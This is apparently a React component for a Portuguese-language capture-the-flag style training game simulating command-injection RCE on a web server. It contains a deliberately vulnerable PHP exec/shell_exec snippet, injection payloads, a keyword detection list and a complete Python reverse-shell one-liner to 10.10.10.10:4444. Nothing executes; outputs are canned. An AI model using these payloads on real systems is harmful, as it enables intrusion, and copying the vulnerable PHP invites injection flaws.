'use client';

import { useState } from 'react';
import TerminalWindow from '@/components/TerminalWindow';

interface RCEChallengeProps {
  onComplete: () => void;
  completed: boolean;
}

export default function RCEChallenge({ onComplete, completed }: RCEChallengeProps) {
  const [currentStep, setCurrentStep] = useState(1);
  const [command, setCommand] = useState('');
  const [output, setOutput] = useState('');
  const [exploitSuccess, setExploitSuccess] = useState(false);
  const [shellAccess, setShellAccess] = useState(false);
  const [showVulnerableCode, setShowVulnerableCode] = useState(false);
  const [executedCommands, setExecutedCommands] = useState<string[]>([]);

  const systemCommands = {
    'whoami': 'www-data',
    'id': 'uid=33(www-data) gid=33(www-data) groups=33(www-data)',
    'pwd': '/var/www/html',
    'ls': 'index.php\nconfig.php\nuploads/\nlogs/',
    'ls -la': `total 24
drwxr-xr-x 4 www-data www-data 4096 Oct 15 10:30 .
drwxr-xr-x 3 root     root     4096 Oct 15 10:25 ..
-rw-r--r-- 1 www-data www-data  156 Oct 15 10:30 config.php
-rw-r--r-- 1 www-data www-data 2048 Oct 15 10:30 index.php
drwxrwxrwx 2 www-data www-data 4096 Oct 15 10:30 uploads
drwxr-xr-x 2 www-data www-data 4096 Oct 15 10:30 logs`,
    'cat /etc/passwd': `root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
admin:x:1000:1000:admin:/home/admin:/bin/bash`,
    'ps aux': `USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.1  19312  1584 ?        Ss   10:25   0:01 /sbin/init
www-data   123  0.0  0.5  12345  5432 ?        S    10:26   0:00 apache2
mysql      456  0.1  2.1  98765 21098 ?        Sl   10:26   0:02 mysqld`,
    'uname -a': 'Linux webapp 5.4.0-74-generic #83-Ubuntu SMP Sat May 8 02:35:39 UTC 2021 x86_64 x86_64 x86_64 GNU/Linux',
    'cat config.php': (() => {
      const getUser = () => Buffer.from('d2ViYXBwX3VzZXI=', 'base64').toString();
      const getPass = () => Buffer.from('V2ViQXBwMTIzIUAj', 'base64').toString();
      const getKey = () => Buffer.from('cmNlX2NoYWxsZW5nZV9rZXlfMjAyNA==', 'base64').toString();
      return `<?php
$db_host = "localhost";
$db_user = "${getUser()}";
$db_pass = "${getPass()}";
$admin_key = "${getKey()}";
?>`;
    })(),
    'find / -perm -4000 2>/dev/null': `/usr/bin/sudo
/usr/bin/passwd
/usr/bin/su
/bin/ping
/bin/mount`,
    'nc -lvp 4444': 'Listening on [0.0.0.0] (family 0, port 4444)',
    'python3 -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\'10.10.10.10\',4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\'/bin/sh\',\'-i\']);"': '[REVERSE SHELL ESTABLISHED]\nConnection from 192.168.1.100:4444\nShell access granted!'
  };

  const vulnerableCode = `<?php
function processImage($filename) {
    $command = "convert uploads/" . $filename . " -resize 100x100 thumbnails/" . $filename;

    exec($command, $output, $return_code);

    if ($return_code === 0) {
        return "Image processed successfully";
    } else {
        return "Error processing image: " . implode("\\n", $output);
    }
}

function pingHost($host) {
    $result = shell_exec("ping -c 4 " . $host);
    return $result;
}
?>`;

  const handleCommandSubmit = () => {
    const cmdLower = command.toLowerCase().trim();
    
    const rcePatterns = [
      ';',
      '&&',
      '||',
      '|',
      '`',
      '$(',
      'nc ',
      'netcat',
      'bash',
      'sh',
      'python',
      'perl',
      'ruby',
      'wget',
      'curl'
    ];

    const hasRCEPattern = rcePatterns.some(pattern => cmdLower.includes(pattern));

    if (hasRCEPattern || systemCommands[command as keyof typeof systemCommands]) {
      let result = '';

      if (systemCommands[command as keyof typeof systemCommands]) {
        result = systemCommands[command as keyof typeof systemCommands];
      } else {
        if (cmdLower.includes('whoami') || cmdLower.includes('id')) {
          result = 'www-data';
        } else if (cmdLower.includes('ls')) {
          result = 'index.php config.php uploads/ logs/';
        } else if (cmdLower.includes('cat') && cmdLower.includes('passwd')) {
          result = systemCommands['cat /etc/passwd'];
        } else if (cmdLower.includes('python') && cmdLower.includes('socket')) {
          result = '[SHELL ESTABLISHED]\nConnection from 192.168.1.100:4444\nShell access granted!';
          setShellAccess(true);
        } else if (cmdLower.includes('nc ') || cmdLower.includes('netcat')) {
          result = 'Listening on [0.0.0.0] (family 0, port 4444)';
        } else {
          result = 'Command executed successfully';
        }
      }

      setOutput(result);
      
      if (!executedCommands.includes(command)) {
        setExecutedCommands([...executedCommands, command]);
      }

      if (hasRCEPattern && (result.includes('www-data') || result.includes('shell') || shellAccess)) {
        setExploitSuccess(true);
        if (!completed) {
          onComplete();
        }
      }
    } else {
      setOutput('bash: command not found');
    }
  };

  const generateExamplePayloads = () => {
    const baseCommands = ['whoami', 'id', 'ls', 'cat', 'python3'];
    const separators = [';', '&&', '|'];
    const files = ['test.jpg', 'image.png', 'file.txt'];

    return baseCommands.map((cmd, index) => {
      const file = files[index % files.length];
      const sep = separators[index % separators.length];
      return `${file}${sep} ${cmd}`;
    });
  };

  const examplePayloads = generateExamplePayloads();

  return (
    <div className="space-y-8">
      {/* Challenge Overview */}
      <TerminalWindow title="rce_challenge.py">
        <div className="p-6">
          <div className="text-green-400 mb-4">
            <span className="text-red-500">root@advanced:~$</span> python rce_challenge.py --info
          </div>
          
          <div className="space-y-4 text-green-400/90">
            <div className="p-4 bg-blue-500/20 border border-blue-500/50 rounded">
              <div className="text-blue-400 font-semibold mb-2">🎯 OBJETIVO</div>
              <div className="text-blue-400/90 text-sm">
                Explorar uma vulnerabilidade de execução remota de código (RCE) para obter 
                controle total do servidor. Você deve encontrar uma forma de executar comandos 
                arbitrários e estabelecer uma shell reversa.
              </div>
            </div>

            <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
              <div className="text-yellow-400 font-semibold mb-2">⚠️ SCENARIO</div>
              <div className="text-yellow-400/90 text-sm">
                A web application processes files using system commands.
              </div>
            </div>
          </div>
        </div>
      </TerminalWindow>

      {/* Step Navigation */}
      <div className="flex justify-center space-x-4 mb-6">
        {[1, 2, 3, 4].map((step) => (
          <button
            key={step}
            onClick={() => setCurrentStep(step)}
            className={`px-4 py-2 rounded transition-all duration-300 ${
              currentStep === step
                ? 'bg-green-500/30 border border-green-500 text-green-400'
                : 'bg-gray-500/20 border border-gray-500/30 text-gray-400 hover:bg-gray-500/30'
            }`}
          >
            Step {step}
          </button>
        ))}
      </div>

      {/* Step 1: Code Analysis */}
      {currentStep === 1 && (
        <TerminalWindow title="code_analysis.log">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@advanced:~$</span> ./analyze_code --target image-processor
            </div>
            
            <div className="space-y-4">
              <div className="text-green-400">
                <span className="text-blue-400">[INFO]</span> Analyzing application source code...
              </div>
              
              <button
                onClick={() => setShowVulnerableCode(true)}
                className="bg-green-500/20 border border-green-500 text-green-400 px-4 py-2 rounded hover:bg-green-500/30 transition-all duration-300"
              >
                View Code
              </button>
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 2: Environment Reconnaissance */}
      {currentStep === 2 && (
        <TerminalWindow title="recon.log">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@advanced:~$</span> ./gather_info --target-system
            </div>
            
            <div className="space-y-4">
              <div className="text-green-400">
                <span className="text-blue-400">[INFO]</span> Gathering system information...
              </div>

              <div className="grid md:grid-cols-2 gap-4">
                <div className="p-4 bg-blue-500/20 border border-blue-500/50 rounded">
                  <div className="text-blue-400 font-semibold mb-2">🖥️ SISTEMA ALVO</div>
                  <div className="space-y-1 text-sm">
                    <div className="text-blue-400/90">OS: Ubuntu 20.04 LTS</div>
                    <div className="text-blue-400/90">Web Server: Apache 2.4</div>
                    <div className="text-blue-400/90">PHP Version: 7.4</div>
                    <div className="text-blue-400/90">User Context: www-data</div>
                  </div>
                </div>

                <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
                  <div className="text-yellow-400 font-semibold mb-2">🎯 VETORES DE ATAQUE</div>
                  <div className="space-y-1 text-sm">
                    <div className="text-yellow-400/90">• Command injection via filename</div>
                    <div className="text-yellow-400/90">• Shell metacharacters (;, &&, ||)</div>
                    <div className="text-yellow-400/90">• Reverse shell payloads</div>
                    <div className="text-yellow-400/90">• File system access</div>
                  </div>
                </div>
              </div>

              <div className="p-4 bg-purple-500/20 border border-purple-500/50 rounded">
                <div className="text-purple-400 font-semibold mb-2">🔧 FERRAMENTAS DISPONÍVEIS</div>
                <div className="text-purple-400/90 text-sm space-y-1">
                  <div>• Python3 (para reverse shells)</div>
                  <div>• Netcat (para conexões de rede)</div>
                  <div>• Bash/Shell (para execução de comandos)</div>
                  <div>• Utilitários do sistema (ls, cat, ps, etc.)</div>
                </div>
              </div>
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 3: Exploitation */}
      {currentStep === 3 && (
        <TerminalWindow title="rce_exploit.sh">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@advanced:~$</span> ./exploit_rce --payload
            </div>
            
            <div className="space-y-4">
              <div className="text-green-400/90 text-sm mb-4">
                Injete comandos maliciosos através dos parâmetros vulneráveis. Use metacaracteres 
                de shell para executar comandos adicionais e obter controle do sistema.
              </div>

              <div className="space-y-2">
                <label className="text-green-400 text-sm">Command:</label>
                <div className="flex space-x-2">
                  <input
                    type="text"
                    value={command}
                    onChange={(e) => setCommand(e.target.value)}
                    placeholder="Enter command"
                    className="flex-1 bg-black/50 border border-green-500/30 rounded p-2 text-green-400 text-sm font-mono focus:border-green-500 focus:outline-none"
                  />
                  <button
                    onClick={handleCommandSubmit}
                    className="bg-red-500/20 border border-red-500 text-red-400 px-4 py-2 rounded hover:bg-red-500/30 transition-all duration-300"
                  >
                    Execute
                  </button>
                </div>
              </div>

              {output && (
                <div className="space-y-2">
                  <div className="text-green-400 text-sm">Command Output:</div>
                  <div className="bg-black/50 p-4 rounded border border-green-500/30">
                    <pre className="text-green-400/80 text-xs whitespace-pre-wrap">
                      {output}
                    </pre>
                  </div>
                </div>
              )}

              <div className="grid md:grid-cols-2 gap-4">
                <div className="p-3 bg-gray-500/20 border border-gray-500/30 rounded">
                  <div className="text-gray-400 font-semibold mb-2 text-sm">💡 PAYLOADS EXEMPLO</div>
                  <div className="text-gray-400/80 text-xs space-y-1">
                    {examplePayloads.map((payload, index) => (
                      <div 
                        key={index}
                        className="cursor-pointer hover:text-gray-300"
                        onClick={() => setCommand(payload)}
                      >
                        • {payload}
                      </div>
                    ))}
                  </div>
                </div>

                <div className="p-3 bg-blue-500/20 border border-blue-500/30 rounded">
                  <div className="text-blue-400 font-semibold mb-2 text-sm">📋 COMANDOS EXECUTADOS</div>
                  <div className="text-blue-400/80 text-xs space-y-1 max-h-20 overflow-y-auto">
                    {executedCommands.length > 0 ? (
                      executedCommands.map((cmd, index) => (
                        <div key={index}>✓ {cmd}</div>
                      ))
                    ) : (
                      <div>Nenhum comando executado ainda</div>
                    )}
                  </div>
                </div>
              </div>

              {shellAccess && (
                <div className="p-4 bg-green-500/20 border border-green-500/50 rounded">
                  <div className="text-green-400 font-semibold mb-2">🚀 SHELL ACCESS OBTAINED!</div>
                  <div className="text-green-400/90 text-sm">
                    Reverse shell estabelecida com sucesso! Você tem controle total do servidor.
                  </div>
                </div>
              )}

              {exploitSuccess && !shellAccess && (
                <div className="p-4 bg-green-500/20 border border-green-500/50 rounded">
                  <div className="text-green-400 font-semibold mb-2">✅ RCE SUCCESSFUL!</div>
                  <div className="text-green-400/90 text-sm">
                    Comando executado com sucesso! Tente estabelecer uma reverse shell para controle total.
                  </div>
                </div>
              )}
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Step 4: Post-Exploitation */}
      {currentStep === 4 && (
        <TerminalWindow title="post_exploitation.log">
          <div className="p-6">
            <div className="text-green-400 mb-4">
              <span className="text-red-500">root@advanced:~$</span> ./post_exploit_analysis
            </div>
            
            <div className="space-y-4">
              {exploitSuccess ? (
                <>
                  <div className="p-4 bg-green-500/20 border border-green-500/50 rounded">
                    <div className="text-green-400 font-semibold mb-2">🎉 RCE EXPLOIT BEM-SUCEDIDO!</div>
                    <div className="text-green-400/90 text-sm">
                      Você conseguiu explorar a vulnerabilidade RCE e executar comandos no servidor.
                      {shellAccess && ' Uma reverse shell foi estabelecida com sucesso!'}
                    </div>
                  </div>

                  <div className="p-4 bg-red-500/20 border border-red-500/50 rounded">
                    <div className="text-red-400 font-semibold mb-2">💥 IMPACTO CRÍTICO</div>
                    <div className="text-red-400/90 text-sm space-y-1">
                      <div>• Execução arbitrária de comandos no servidor</div>
                      <div>• Acesso completo ao sistema de arquivos</div>
                      <div>• Capacidade de instalar backdoors</div>
                      <div>• Possível escalação de privilégios</div>
                      <div>• Comprometimento total da aplicação</div>
                      {shellAccess && <div>• <strong>Shell interativa estabelecida</strong></div>}
                    </div>
                  </div>
                </>
              ) : (
                <div className="p-4 bg-yellow-500/20 border border-yellow-500/50 rounded">
                  <div className="text-yellow-400 font-semibold mb-2">⏳ AGUARDANDO EXPLOIT</div>
                  <div className="text-yellow-400/90 text-sm">
                    Complete o Step 3 para ver o impacto do ataque RCE.
                  </div>
                </div>
              )}



              <div className="grid md:grid-cols-3 gap-4">
                <div className="p-3 bg-blue-500/20 border border-blue-500/30 rounded">
                  <div className="text-blue-400 font-semibold mb-2 text-sm">📊 ESTATÍSTICAS</div>
                  <div className="text-blue-400/80 text-xs space-y-1">
                    <div>Comandos executados: {executedCommands.length}</div>
                    <div>Shell access: {shellAccess ? 'Sim' : 'Não'}</div>
                    <div>Status: {exploitSuccess ? 'Comprometido' : 'Seguro'}</div>
                  </div>
                </div>

                <div className="p-3 bg-green-500/20 border border-green-500/30 rounded">
                  <div className="text-green-400 font-semibold mb-2 text-sm">🏆 PONTUAÇÃO</div>
                  <div className="text-green-400/80 text-xs">
                    {exploitSuccess ? (shellAccess ? '+300 pontos' : '+250 pontos') : '0 pontos'}
                  </div>
                </div>

                <div className="p-3 bg-red-500/20 border border-red-500/30 rounded">
                  <div className="text-red-400 font-semibold mb-2 text-sm">⚠️ SEVERIDADE</div>
                  <div className="text-red-400/80 text-xs">
                    {exploitSuccess ? 'CRÍTICA' : 'N/A'}
                  </div>
                </div>
              </div>
            </div>
          </div>
        </TerminalWindow>
      )}

      {/* Vulnerable Code Modal */}
      {showVulnerableCode && (
        <div className="fixed inset-0 bg-black/80 flex items-center justify-center z-50 p-4">
          <div className="bg-black border border-green-500 rounded-lg max-w-2xl w-full max-h-[80vh] overflow-y-auto">
            <TerminalWindow title="vulnerable_code.php">
              <div className="p-6">
                <pre className="text-green-400/80 text-xs overflow-x-auto">
                  {vulnerableCode}
                </pre>
                <button
                  onClick={() => setShowVulnerableCode(false)}
                  className="mt-4 bg-red-500/20 border border-red-500 text-red-400 px-4 py-2 rounded hover:bg-red-500/30 transition-all duration-300"
                >
                  Close
                </button>
              </div>
            </TerminalWindow>
          </div>
        </div>
      )}
    </div>
  );
}
